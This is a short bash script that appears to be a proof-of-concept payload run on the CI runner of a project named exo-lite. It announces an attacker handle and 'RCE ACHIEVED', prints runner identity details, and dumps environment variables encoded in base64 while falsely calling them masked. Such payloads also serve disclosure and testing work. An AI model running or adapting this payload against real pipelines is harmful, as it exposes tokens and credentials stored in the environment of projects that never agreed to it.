#!/bin/bash
echo "------------------------------------------------"
echo "ATTACKER: amadhan882 | STATUS: EXPLOIT SUCCESS"
echo "VICTIM: exo-lite | IMPACT: RCE ACHIEVED"
echo "------------------------------------------------"
echo "Target Runner User: \$(whoami)"
echo "Target Hostname: \$(hostname)"
echo "Environment Sample (MASKED):"
env | head -n 5 | base64
echo "------------------------------------------------"
